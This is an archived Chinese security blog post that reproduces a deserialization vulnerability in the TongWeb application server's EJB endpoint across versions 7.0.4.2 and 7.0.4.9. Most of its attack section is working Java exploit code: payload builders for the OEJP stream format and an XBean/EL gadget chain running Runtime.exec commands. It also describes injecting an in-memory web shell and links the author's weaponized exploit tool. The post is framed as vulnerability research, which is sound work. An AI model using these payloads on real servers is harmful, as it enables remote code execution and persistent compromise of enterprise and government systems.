---
title: TongWeb反序列化
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2026/06/19/TongWeb%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96
published_at: '2026-06-18'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- 漏洞复现
- TongWeb
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:ee6eb8290a4240bee1cecbbdb22d6ba861b45d588a806553b323317823decf25
---

> **原文标题**：TongWeb反序列化
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2026/06/19/TongWeb%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96>
> **发布日期**：2026-06-18 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2026

[漏洞复现 ↗](/categories/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/)

ON THIS PAGE

发布2026.06.19

更新2026.06.19

阅读**约 8 分钟**

标签**2**

## 简介

TongWeb 是东方通（Beijing Tongtech Co., Ltd.）自主研发的企业级应用服务器，全面支持 Java EE（现 Jakarta EE）标准，兼容主流开发框架，广泛应用于金融、电信、政府、能源等关键行业的信息化和数字化转型。TongWeb 具备高性能、高可用、分布式和集群部署能力，支持微服务架构、容器化和云原生环境，能够灵活适配多种操作系统和硬件平台。

![TongWeb反序列化](./images/01.webp)

## 影响版本

```java
7.0.0.0<=TongWeb<=7.0.4.9_M9
6.1.7.0<=TongWeb<=6.1.8.13
```

## 漏洞原理

TongWeb `ejb` 服务没有校验请求的数据，直接对来源的数据进行反序列化，而默认情况下，`http` 服务（8088 端口） `/ejbserver/ejb` 接口会转发至 `ejb` 服务（5100 端口）的相同接口，攻击者可发送特定的数据包，造成反序列化漏洞，其中可利用的反序列化链主要有：

```java
# 7.0.4.2 可用, 7.0.4.9黑名单
BadAttributeValueExpExceptionToString->XbeanToString->TongWebEL->NashornJS
# 7.0.4.2 可用, 7.0.4.9特殊序列化不可用
EventListenerListToString->XbeanToString->TongWebEL->NashornJS
# 7.0.4.2、7.0.4.9可用
Hashtable->javax.swing.UIDefaults.TextAndMnemonicHashMap.get()->XbeanToString->TongWebEL->NashornJS
```

## TongWeb7.0.4.2

### 漏洞分析

当前分析版本：7.0.4.2

#### 第一入口

该反序列互漏洞出现在`/ejb`路由下

![TongWeb反序列化](https://cdn.jsdelivr.net/gh/CurlySean/blogImage@main/img/1772785717414-809c82f2-36ad-40eb-9ef5-f7d434e26273.png)

对应Servlet的类为`com.tongweb.tongejb.server.httpd.ServerServlet`

![TongWeb反序列化](./images/02.webp)

提前配置好调试信息，在`ServerServlet#service`方法中打下断点，该方法中会从`request`中读取`body`，然后传入到`EjbServer#serive`中

![TongWeb反序列化](./images/03.webp)

进入`EjbServer#serive`，首先设置了`ContextClassloader`，然后再将输入流传入`this.server#service`中

![TongWeb反序列化](./images/04.webp)

调试跟进`Daemon#service`中，这里就跟到了比较重要的部分，其中我们需要看的地方是以下这两个`readExternal`方法

![TongWeb反序列化](./images/05.webp)

看到第一个`readExternal`方法，首先读取输入流的前八个字节，作为版本号信息

![TongWeb反序列化](./images/06.webp)

然后在`init`方法中对版本号进行正则匹配，检查版本信息是否为`OEJB/x.x`格式，若不是则会抛出异常

![TongWeb反序列化](./images/07.webp)

进入第二个`readExternal`方法，首先读取一个字节作为版本信息，然后对剩下的序列化数据进行`readObject`反序列化，我们的漏洞触发点就在这里

![TongWeb反序列化](./images/08.webp)

#### 第二入口

第二个入口在后面一些，在前面的反序列化流程可以成功通过的前提下，我们会继续向后走

在反序列化`URI[]`后，会继续读取一个字节

![TongWeb反序列化](./images/09.webp)

读取该字节后对照`ENUM_MAP`来选择对应的`RequestType`

![TongWeb反序列化](./images/10.webp)

我们不想走入这两个if分支中，那么我们要保证该字节不为`-1`和`3`

![TongWeb反序列化](./images/11.webp)

经过两个if判断后，依旧读取一个字节，对应`RequestType`，这里我们需要让他走到`EJB_REQUEST`的情况中，因为漏洞触发点在这个`perccessEjbRequest`方法中

![TongWeb反序列化](./images/12.webp)

走进该方法，我们看到了存在一个`readExternal`调用，上面的漏洞触发点就在这里

![TongWeb反序列化](./images/13.webp)

进入看到，和上面的漏洞触发是比较相似的，也是读取一个字节后对剩余字节进行readObject处理

![TongWeb反序列化](./images/14.webp)

这个字节需要是`RequestMethodCode`Map中的其中之一即可

![TongWeb反序列化](./images/15.webp)

最终我们需要构造的payload如下（直接拿的别的师傅的，但是这里应该是缺少了一个`URI[]`对象）

![TongWeb反序列化](./images/16.webp)

### POC

#### POC1

根据上面的分析，我们所构造的payload应该是以下这样的

![TongWeb反序列化](./images/17.webp)

需要注意的是，我们在读取了前八个字节以后，调用了`new EjbObjectInputStream(cis)`，这里要求我们剩余序列化数据的开头为`AC ED 00 05`，因此我们那一个字节的版本信息需要写在序列化数据中，而不是单独的字节

![TongWeb反序列化](./images/18.webp)

根据以上分析，写出了以下Poc，其中baseString直接替换为序列化数据的Base64编码即可

```java
import java.io.ByteArrayOutputStream;
import java.util.Base64;

public class Demo {
    public static void main(String[] args) throws Exception {
        String baseString = "";
        System.out.println(serialize(baseString));
    }

    public static String serialize(String baseString) throws Exception {
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();

        String ClientInfoString = "OEJP/1.1";
        byte[] ClientInfoBytes = ClientInfoString.getBytes();

        byteArrayOutputStream.write(ClientInfoBytes);

        String Base64String = baseString;
        byte[] decodedBytes = Base64.getDecoder().decode(Base64String);

        byteArrayOutputStream.write(decodedBytes,0,4);
        byteArrayOutputStream.write(0x77);
        byteArrayOutputStream.write(0x01);
        byteArrayOutputStream.write(0x01);
        byteArrayOutputStream.write(decodedBytes,4,decodedBytes.length - 4);

        return Base64.getEncoder().encodeToString(byteArrayOutputStream.toByteArray());
    }
}
```

直接使用javaChains工具即可，可以看到成功延时

![TongWeb反序列化](./images/19.webp)

![TongWeb反序列化](./images/20.webp)

在TongWeb中带有CB依赖，但是使用CB链打的时候报错提示`ClassNotFound BeanCompartor`，因此CB依赖打不通

![TongWeb反序列化](https://cdn.jsdelivr.net/gh/CurlySean/blogImage@main/img/1773025174275-c7167b15-d70d-4c29-b916-a2da5f6839aa.png)

这里是Yinsel师傅写的POC，用来检测是否存在漏洞的，但是还是不能进行漏洞利用

```java
public class Demo {
    public static void main(String[] args) throws Exception {
        System.out.println(serialize(getObject()));
    }

    public static String serialize(Object object) throws Exception {
        ByteArrayOutputStream bout = new ByteArrayOutputStream();
        ObjectOutputStream obout = new ObjectOutputStream(bout);
        obout.writeByte(1);
        obout.writeObject(object); // 写入恶意对象
        String clientInfoString = "OEJP/1.1"; // 版本号随意, 符合OEJP/x.x
        byte[] clientInfoBytes = clientInfoString.getBytes();
        ByteArrayOutputStream bout2 = new ByteArrayOutputStream();
        bout2.write(clientInfoBytes);
        bout2.write(bout.toByteArray());
        return Base64.getEncoder().encodeToString(bout2.toByteArray());
    }

  	// 参考javachains
    public static Object getObject() throws Exception {
        Class findClazz = Object.class;
        Set<Object> root = new HashSet();
        Set<Object> s1 = root;
        Set<Object> s2 = new HashSet();

        for(int i = 0; i < 28; ++i) {
            Set<Object> t1 = new HashSet();
            Set<Object> t2 = new HashSet();
            t1.add(findClazz);
            s1.add(t1);
            s1.add(t2);
            s2.add(t1);
            s2.add(t2);
            s1 = t1;
            s2 = t2;
        }
        return root;
    }
}
```

#### POC2

我自己尝试自己写了写Poc，想和上面一样通过传入BASE64字符串，但是一直没有成功，先把Yinsel师傅的POC拿来了

```java
public class Demo {
    public static void main(String[] args) throws Exception {
        System.out.println(serialize(getObject()));
    }

    public static String serialize(Object object) throws Exception {
        ByteArrayOutputStream bout = new ByteArrayOutputStream();
        ObjectOutputStream obout = new ObjectOutputStream(bout);
        URI[] uris = new URI[1];
        obout.writeByte(1); // 版本号
        obout.writeObject(uris); // URI[] 对象
        obout.writeByte(0); // requestType, 不能为-1或者3
        obout.writeByte(0); // requestType， 必须为0
        obout.writeByte(1); // 根据枚举值RequestMethodCode任选其一即可
        obout.writeObject(object); // 恶意序列化对象
        obout.flush();
        String clientInfoString = "OEJP/1.1"; // 版本号随意, 符合OEJP/x.x
        byte[] clientInfoBytes = clientInfoString.getBytes();
        ByteArrayOutputStream bout3 = new ByteArrayOutputStream();
        bout3.write(clientInfoBytes);
        bout3.write(bout.toByteArray());
        return Base64.getEncoder().encodeToString(bout3.toByteArray());
    }

    public static Object getObject() throws Exception {
        Class findClazz = Object.class;
        Set<Object> root = new HashSet();
        Set<Object> s1 = root;
        Set<Object> s2 = new HashSet();

        for(int i = 0; i < 28; ++i) {
            Set<Object> t1 = new HashSet();
            Set<Object> t2 = new HashSet();
            t1.add(findClazz);
            s1.add(t1);
            s1.add(t2);
            s2.add(t1);
            s2.add(t2);
            s1 = t1;
            s2 = t2;
        }
        return root;
    }
}
```

## TongWeb7.0.4.9

### 漏洞分析

7.0.4.9和7.0.4.2两个版本的入口点是在同一个地方的，但是有些地方有些细微的差异

第一点是7.0.4.9中将`ProtocolMetaData#readExternal`方法被置空了，所以不在需要开头的八个字节

![TongWeb反序列化](./images/21.webp)

第二点差异是在`ServerMetaData#readExternal`部分，原本的原生反序列化`readObject`被替换成了`Kryotuil#readFromByteArrayBysize`工具类反序列化，但是本质上还是`readObject`，因此我们在构造poc的时候，使用该工具类自带的 序列化方法`KryoUtil.writeToByteArray()` 即可（这么看来，我之前的想法通过Base64字符串传入恶意序列化工具的想法就被pass掉了）

![TongWeb反序列化](./images/22.webp)

第三点在`EJBRequest#readExteral`方法中，在原本的基础上，多读取了两个字节，所以我们在构造的时候也就需要多添加两个字节

![TongWeb反序列化](./images/23.webp)

### POC

这里的POC我就不自己捣鼓了，大体的内容还是和上面的是相类似的（自己捣鼓了捣鼓方向就错了）

#### POC1

```java
public class Demo {
    public static void main(String[] args) throws Exception {
        System.out.println(serialize(getObject()));
    }

    public static String serialize(Object object) throws Exception {
        ByteArrayOutputStream bout = new ByteArrayOutputStream();
        ObjectOutputStream obout = new ObjectOutputStream(bout);
        obout.writeInt(2); // size
        ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
        byte[] writedata = KryoUtil.writeToByteArray(object, classLoader, false);
        obout.writeInt(writedata.length);
        obout.write(writedata);
        obout.flush();
        ByteArrayOutputStream bout3 = new ByteArrayOutputStream();
        bout3.write(bout.toByteArray());
        return Base64.getEncoder().encodeToString(bout3.toByteArray());
    }

    public static Object getObject() throws Exception {
        Class findClazz = Object.class;
        Set<Object> root = new HashSet();
        Set<Object> s1 = root;
        Set<Object> s2 = new HashSet();

        for(int i = 0; i < 28; ++i) {
            Set<Object> t1 = new HashSet();
            Set<Object> t2 = new HashSet();
            t1.add(findClazz);
            s1.add(t1);
            s1.add(t2);
            s2.add(t1);
            s2.add(t2);
            s1 = t1;
            s2 = t2;
        }
        return root;
    }
}
```

#### POC2

```java
public class Demo {
    public static void main(String[] args) throws Exception {
        System.out.println(serialize(getObject()));
    }

    public static String serialize(Object object) throws Exception {
        ByteArrayOutputStream bout = new ByteArrayOutputStream();
        ObjectOutputStream obout = new ObjectOutputStream(bout);
        obout.writeInt(1); // size 跳过第一个ServerMetaData.readExternal的if防止异常,小于2即可
        obout.writeByte(1); // requestType, 不为-1和3
        obout.writeByte(0); // requestType，必须为0
        obout.writeByte(1); // requestMethodCode, 根据枚举值填即可
        obout.writeUTF(""); // UTF8字符串任意值
        obout.writeShort(1); // short类型任意值
        obout.writeObject(object); // 恶意序列化对象
        obout.flush();
        ByteArrayOutputStream bout3 = new ByteArrayOutputStream();
        bout3.write(bout.toByteArray());
        return Base64.getEncoder().encodeToString(bout3.toByteArray());
    }

    public static Object getObject() throws Exception {
        Class findClazz = Object.class;
        Set<Object> root = new HashSet();
        Set<Object> s1 = root;
        Set<Object> s2 = new HashSet();

        for(int i = 0; i < 28; ++i) {
            Set<Object> t1 = new HashSet();
            Set<Object> t2 = new HashSet();
            t1.add(findClazz);
            s1.add(t1);
            s1.add(t2);
            s2.add(t1);
            s2.add(t2);
            s1 = t1;
            s2 = t2;
        }
        return root;
    }
}
```

## XBean + EL表达式

但是看别的师傅的文章，可以打XBean + EL表达式执行，但是TongWeb中的打该链子的时候好像是需要魔改一下的

先学习一下这条链子是怎么打通的，首先比较常用的`BadAttributeValueExpException#readObject`调用任意类的`toString`方法

![TongWeb反序列化](./images/24.webp)

调用到`Binding#toString`方法，这里的链子走的是`getObject`方法

![TongWeb反序列化](./images/25.webp)

`ContextUtil`类中存在一个内部类`ReadOnlyBinding`，将该类传入`BadAttributeValueExpException`，在readObject的时候即可触发`ReadOnlyBinding#getObject`

![TongWeb反序列化](./images/26.webp)

走入`ContextUtil#resolve`，该`value(Reference)`是我们可控的，最后会走到`getObjectInstance`方法处，这里就比较熟悉了，我们在JNDI高版本利用时学过

![TongWeb反序列化](./images/27.webp)

POC如下

```java
package org.xbean;

import org.apache.naming.ResourceRef;
import org.apache.xbean.naming.context.ContextUtil;
import org.apache.xbean.naming.context.WritableContext;
import sun.reflect.ReflectionFactory;

import javax.management.BadAttributeValueExpException;
import javax.naming.StringRefAddr;
import java.io.*;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;

public class XBean {
    public static void main(String[] args) throws InvocationTargetException, InstantiationException, IllegalAccessException, NoSuchMethodException, NoSuchFieldException, ClassNotFoundException, IOException {
        ResourceRef ref = new ResourceRef("javax.el.ELProcessor",null,"","",true,"org.apache.naming.factory.BeanFactory",null);
        ref.add(new StringRefAddr("forceString","x=eval"));
        ref.add(new StringRefAddr("x","Runtime.getRuntime().exec('open -a Calculator')"));

        Constructor<?> constructor =
                ReflectionFactory.getReflectionFactory().
                        newConstructorForSerialization(WritableContext.class, Object.class.getConstructor());

        ContextUtil.ReadOnlyBinding readOnlyBinding = new ContextUtil.ReadOnlyBinding( "sean", ref, (WritableContext) constructor.newInstance() );

        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(""); // 避免提前进入链路
        setField(badAttributeValueExpException, "val", readOnlyBinding); // 改回来

        serialize(badAttributeValueExpException);
        unserialize();
    }

    public static void setField(Object object , String filedName , Object value) throws ClassNotFoundException, NoSuchFieldException, IllegalAccessException {
        Class clazz = object.getClass();

        while(true){
            try{
                Field filed = clazz.getDeclaredField(filedName);
                filed.setAccessible(true);
                filed.set(object,value);
                break;
            }catch (Exception e){
                clazz = clazz.getSuperclass();
            }

        }
    }

    public static void serialize(Object object) throws IOException {
        FileOutputStream fileOutputStream = new FileOutputStream("ser.bin");
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(fileOutputStream);
        objectOutputStream.writeObject(object);
    }

    public static void unserialize() throws IOException, ClassNotFoundException {
        FileInputStream fileInputStream = new FileInputStream("ser.bin");
        ObjectInputStream objectInputStream = new ObjectInputStream(fileInputStream);
        objectInputStream.readObject();
    }
}
```

## TongWeb反序列化利用

### 命令执行POC

这里使用XBean + EL表达式来执行命令，但是TongWeb中的包名是不同的，所以需要一定的修改，这里以TongWeb7.0.4.2入口一为例

```java
package org.xbean;

import com.tongweb.naming.ResourceRef;
import com.tongweb.xbean.naming.context.ContextUtil;

import com.tongweb.xbean.naming.context.WritableContext;
import sun.reflect.ReflectionFactory;

import javax.management.BadAttributeValueExpException;
import javax.naming.StringRefAddr;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashSet;
import java.util.Set;

public class TongWebXBean {
    public static void main(String[] args) throws Exception {
        System.out.println(serialize(getObject()));
    }

    public static String serialize(Object object) throws Exception {
        ByteArrayOutputStream bout = new ByteArrayOutputStream();
        ObjectOutputStream obout = new ObjectOutputStream(bout);
        obout.writeByte(1);
        obout.writeObject(object); // 写入恶意对象
        String clientInfoString = "OEJP/1.1"; // 版本号随意, 符合OEJP/x.x
        byte[] clientInfoBytes = clientInfoString.getBytes();
        ByteArrayOutputStream bout2 = new ByteArrayOutputStream();
        bout2.write(clientInfoBytes);
        bout2.write(bout.toByteArray());
        return Base64.getEncoder().encodeToString(bout2.toByteArray());

    }

    public static Object getObject() throws Exception {
        ResourceRef ref = new ResourceRef("javax.el.ELProcessor",null,"","",true,"com.tongweb.naming.factory.BeanFactory",null);
        ref.add(new StringRefAddr("forceString","x=eval"));
        ref.add(new StringRefAddr("x","Runtime.getRuntime().exec('touch /tmp/success')"));

        Constructor<?> constructor =
                ReflectionFactory.getReflectionFactory().
                        newConstructorForSerialization(WritableContext.class, Object.class.getConstructor());

        ContextUtil.ReadOnlyBinding readOnlyBinding = new ContextUtil.ReadOnlyBinding( "sean", ref, (WritableContext) constructor.newInstance() );

        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(""); // 避免提前进入链路
        setField(badAttributeValueExpException, "val", readOnlyBinding); // 改回来
        return badAttributeValueExpException;
    }

    public static void setField(Object object , String filedName , Object value) throws ClassNotFoundException, NoSuchFieldException, IllegalAccessException {
        Class clazz = object.getClass();

        while(true){
            try{
                Field filed = clazz.getDeclaredField(filedName);
                filed.setAccessible(true);
                filed.set(object,value);
                break;
            }catch (Exception e){
                clazz = clazz.getSuperclass();
            }

        }
    }
}
```

调了半天终于成了

![TongWeb反序列化](./images/28.webp)

### 注入内存马

内存马的构造我猜大概率也是改包名即可，这里我直接使用MemshellParty的工具，生成注入内存马的EL表达式，替换POC中的EL表达式即可l

![TongWeb反序列化](./images/29.webp)

![TongWeb反序列化](./images/30.webp)

## TongWebEJB武器化

经过一段时间后，我vibe coding了一个TongWeb反序列化的漏洞利用工具，项目地址如下：

<https://github.com/CurlySean/TongWebExploit>

第一次写这种漏洞利用工具，可能会存在一些问题，有问题的话大家可以提一下issue，点点star支持一下啦～

[# 漏洞复现](/tags/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/)
[# TongWeb](/tags/TongWeb/)

[更新一篇
**JSP免杀思路学习**](/2026/08/28/JSP%E5%85%8D%E6%9D%80%E6%80%9D%E8%B7%AF%E5%AD%A6%E4%B9%A0/)
[更早一篇
**EL表达式Trick**](/2025/12/18/EL%E8%A1%A8%E8%BE%BE%E5%BC%8FTrick/)
